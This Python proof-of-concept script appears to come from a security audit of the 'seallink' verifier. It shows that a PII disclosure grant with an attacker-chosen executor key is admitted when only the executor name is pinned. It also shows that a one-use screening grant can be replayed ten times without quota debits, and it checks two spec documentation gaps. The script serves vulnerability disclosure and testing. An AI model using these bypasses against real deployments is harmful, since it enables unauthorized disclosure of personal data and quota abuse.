#!/usr/bin/env python3
"""
PoC for H-S5-14 (Class I — Confirmed Spec + Implementation Exploit, MEDIUM):
1. Class I in `verify_federation_disclosure` (`tools/seallink_verifier.py:20947-20975, 21281-21287`,
   `SPEC-07 §3` L56/L70):
   - (A) Phase-2 `pii_disclosure` requires ONLY `policy["local_executor_name"]` (making
     `local_executor.key` / `executor_cfg.key` optional!). A vault setting only the mandatory
     `local_executor_name` ADMITS a Phase-2 disclosure grant whose `executor.key` is an
     **attacker-chosen key**!
   - (B) Phase-1 `screening` checks `int(q["max"]) <= policy["max_screening_cap"]` statically
     with ZERO `FencedJournal` quota debiting — admitting 10+ consecutive replays of a `max="1"`
     screening grant with `j.pos == 0`!
2. Class II spec gaps verified against code:
   - `verify_set_entry` (L4613) & `verify_member_entry_proof` (L16035) defer `record_head` until
     post-Merkle-proof (omitted in `SPEC-03 §3.1` L87).
   - `verify_tier2_name_history_page` (L15226) cross-checks `page.next_cursor.at_height_snapshot`
     (omitted from `PROFILE-artifact-v1 §3` L68/L70).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-14:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-14:{lbl}".encode("utf-8")).hex()


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    ver = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "federated-screening"},
    )

    tip_h = 750000
    now = 1770000000
    blks = {_h32(f"blk-{h}"): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("fund")
    fund_txid = _h32("fund-tx")

    k_alice_own = _kp("alice-own")
    k_alice_gr = _kp("alice-gr")
    k_alice_dev = _kp("alice-dev")
    k_alice_dseal = _kp("alice-dseal")
    k_peer_own = _kp("peer-own")
    k_gseal = _kp("gseal")
    k_real_vault = _kp("real-vault-key")
    k_attacker_vault = _kp("attacker-vault-key")

    alice_reg = {"txid": _h32("alice-reg"), "vout": 0}
    alice_pin = {"name": "id/alice", "owner_policy": k_alice_own["owner_pol"], "registration": alice_reg}
    peer_reg = {"txid": _h32("peer-reg"), "vout": 0}
    peer_pin = {"name": "id/peer", "owner_policy": k_peer_own["owner_pol"], "registration": peer_reg}

    dseal_txid = _h32("dseal-tx")
    gseal_txid = _h32("gseal-tx")
    ganc_txid = _h32("ganc-tx")

    # Device entry (ceiling=2) for L2 owner command
    dev_entry = {
        "ceiling": 2,
        "key": k_alice_dev["xonly"],
        "label": "alice-l2-dev",
        "network": "main",
        "owner": "id/alice",
        "presence": "declared",
        "salt": _h32("dev-salt"),
        "seal": {"script_policy": k_alice_dseal["owner_pol"], "txid": dseal_txid, "vout": 0},
        "type": "seallink-device-entry/1",
    }
    dev_root, dev_proofs = sl.build_salted_set_merkle([dev_entry], depth=16, mask_seed=bytes.fromhex(_h32("mask-d")))
    dev_head = {"merkle_root": dev_root, "network": "main", "owner": "id/alice", "seq": 1, "set_kind": "devices", "type": "seallink-set-head/1"}
    alice_man = {
        "network": "main",
        "owner": "id/alice",
        "seq": 1,
        "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(dev_head)}},
        "type": "seallink-manifest/1",
    }
    dev_proof = {"entry": dev_entry, "head": dev_head, "proof": dev_proofs[sl.signing_digest(dev_entry).hex()]}

    # Grant targeting id/vault BUT with ATTACKER-CONTROLLED executor.key!
    gp = {
        "capabilities": [
            {
                "action": "mail/read",
                "quotas": [{"kind": "seallink/count", "max": "1", "resource": "mailbox:id/alice:primary", "unit": "messages", "window": "term"}],
                "target": "mailbox:id/alice:primary",
                "where": {},
            }
        ],
        "executor": {"key": k_attacker_vault["xonly"], "name": "id/vault"},  # ATTACKER KEY != k_real_vault!
        "genesis": GENESIS,
        "issuer": {**alice_pin, "role_policy": {"m": 1, "pks": [k_alice_gr["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 5,
        "recent_block": _h32(f"blk-{tip_h - 10}"),
        "recipient": {"mode": "name", **peer_pin},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": k_gseal["owner_pol"], "txid": gseal_txid, "vout": 0}},
        "type": "seallink-grant/1",
    }
    g_env = sl.sign_envelope(gp, [k_alice_gr["sk"]])
    gid = sl.object_id(gp)
    iss_commit = sl.signing_digest({"genesis": GENESIS, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}).hex()

    alice_hist = make_name_history(
        "id/alice", alice_reg, k_alice_own["owner_pol"],
        {"link": {"grant": k_alice_gr["xonly"]}, "m": {"h": sl.content_addr(alice_man), "s": 1}},
        first_height=tip_h - 2000, update_height=tip_h - 1000,
    )
    peer_hist = make_name_history("id/peer", peer_reg, k_peer_own["owner_pol"], {}, first_height=tip_h - 2000, update_height=tip_h - 1000)
    for hist in (alice_hist, peer_hist):
        for u in hist["updates"]:
            u["block_hash"] = _h32(f"blk-{u['confirmed_height']}")
            u["block_time"] = btimes[str(u["confirmed_height"])]

    ch = ChainView({
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _h32(f"blk-{tip_h}"),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now, "clock_watermark": now - 100,
        "tip_median_time_past": now - 300, "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h, "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")}, "end": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")}},
        "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True}, {"id": "p2", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True}],
        "blocks": blks, "block_times": btimes, "names": {"id/alice": alice_hist, "id/peer": peer_hist},
        "txs": {
            fund_txid: {"block_hash": _h32(f"blk-{tip_h - 2500}"), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}}},
            dseal_txid: {"block_hash": _h32(f"blk-{tip_h - 20}"), "block_time": btimes[str(tip_h - 20)], "confirmed_height": tip_h - 20, "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])], "outputs": {"0": {"script_pubkey_hex": k_alice_dseal["spk"], "value_sat": 1000}}},
            gseal_txid: {"block_hash": _h32(f"blk-{tip_h - 8}"), "block_time": btimes[str(tip_h - 8)], "confirmed_height": tip_h - 8, "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])], "outputs": {"0": {"script_pubkey_hex": k_gseal["spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000}}},
            ganc_txid: {"block_hash": _h32(f"blk-{tip_h - 6}"), "block_time": btimes[str(tip_h - 6)], "confirmed_height": tip_h - 6, "inputs": [make_segwit_input(gseal_txid, 1, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])], "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, iss_commit).hex(), "value_sat": 0}}},
        },
    })

    # --- EXPLOIT A: Phase-2 pii_disclosure admits attacker-controlled grant.executor.key when only mandatory local_executor_name is set ---
    df = {"email": _h32("alice@example.org")}
    fsha = sl.pii_disclosure_digest("id/alice", "id/peer", "id/vault", df)
    cmd_env = sl.sign_envelope(
        {
            "arguments": {"fields_sha256": fsha, "grant_id": gid, "recipient_name": "id/peer", "route_mode": "direct"},
            "command": "approve-pii-disclosure",
            "exp": now + 300,
            "genesis": GENESIS,
            "iat": now - 10,
            "level": 2,
            "network": "main",
            "nonce": "a" * 64,
            "owner": "id/alice",
            "target_executor": "id/vault",
            "type": "seallink-owner-command/1",
        },
        [k_alice_dev["sk"]],
    )
    policy_p2_min = {
        "disclosure_fields": df,
        "local_executor_name": "id/vault",  # Only mandatory field per SPEC-07 §3 L56! No local_executor.key!
        "trust_root_pin": alice_pin,
        "trusted_peers": ["id/peer"],
    }
    peer_ctx_p2 = {
        "approval_command": cmd_env,
        "device_proof": dev_proof,
        "issuance_txid": ganc_txid,
        "peer_id": "id/peer",
        "phase": "pii_disclosure",
        "route_hops": [{"actor": "id/peer", "role": "recipient"}],
    }
    j_p2 = FencedJournal(_h32("j-p2"), chain_scope=("main", GENESIS))
    r_p2 = ver.verify_federation_disclosure(policy_p2_min, peer_ctx_p2, g_env, ch, presented_manifests={"id/alice": alice_man}, journal=j_p2)
    assert r_p2.verdict == "ADMIT", f"Expected Phase-2 unpinned executor.key ADMIT, got {r_p2}"

    # Negative Control A: when policy DOES explicitly pin local_executor.key == k_real_vault, it refuses GRANT_EXECUTOR_MISMATCH!
    policy_p2_pinned = {**policy_p2_min, "local_executor": {"key": k_real_vault["xonly"], "name": "id/vault"}}
    j_p2_nc = FencedJournal(_h32("j-p2-nc"), chain_scope=("main", GENESIS))
    r_p2_nc = ver.verify_federation_disclosure(policy_p2_pinned, peer_ctx_p2, g_env, ch, presented_manifests={"id/alice": alice_man}, journal=j_p2_nc)
    assert r_p2_nc.verdict == "REFUSE" and r_p2_nc.refusal_code == "GRANT_EXECUTOR_MISMATCH"

    # --- EXPLOIT B: Phase-1 max_screening_cap=1 admits 10 consecutive replays with ZERO journal debits! ---
    policy_p1 = {
        "max_screening_cap": 1,
        "trust_root_pin": alice_pin,
        "trusted_peers": ["id/peer"],
    }
    peer_ctx_p1 = {"issuance_txid": ganc_txid, "peer_id": "id/peer", "phase": "screening"}
    j_p1 = FencedJournal(_h32("j-p1"), chain_scope=("main", GENESIS))
    for i in range(10):
        r_p1 = ver.verify_federation_disclosure(policy_p1, peer_ctx_p1, g_env, ch, journal=j_p1)
        assert r_p1.verdict == "ADMIT", f"Phase-1 call #{i+1} failed: {r_p1}"
    assert j_p1.pos == 0, f"Expected 0 journal writes/debits across 10 Phase-1 calls on max=1 grant, got {j_p1.pos}"

    # --- CLASS II SPEC GAPS: verify_member_entry_proof record_head deferral & Tier-2 at_height_snapshot ---
    j_mp = FencedJournal(_h32("j-mp"), chain_scope=("main", GENESIS))
    bad_mp = {"entry": dev_entry, "head": dev_head, "proof": {**dev_proof["proof"], "root": _h32("wrong-root")}}
    r_mp = ver.verify_member_entry_proof(bad_mp, peer_pin, "id/alice", alice_man, ch, journal=j_mp)
    assert r_mp.verdict == "REFUSE" and j_mp.pos == 0, "Reference verify_member_entry_proof defers record_head (undocumented in SPEC-03 §3.1 L87)"
    prof_art = (ROOT / "profiles/PROFILE-artifact-v1.md").read_text(encoding="utf-8")
    l70_list = "{name, registration, txid, vout, height, owner_policy, registration_height, h_seg, last_tx_index, entries_seen, writer_verified, tip_value_validated, custody_broken}"
    assert l70_list in prof_art, "Expected PROFILE-artifact-v1 §3 L70 next_cursor equality list"
    assert "at_height_snapshot" not in l70_list and "last_block_hash" not in l70_list

    print("PASS H-S5-14 (Class I, MEDIUM): Phase-2 verify_federation_disclosure admits attacker executor.key without optional key pin; Phase-1 max_screening_cap=1 allows 10x replay with 0 debits; Class II member_proof/SPV gaps verified.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
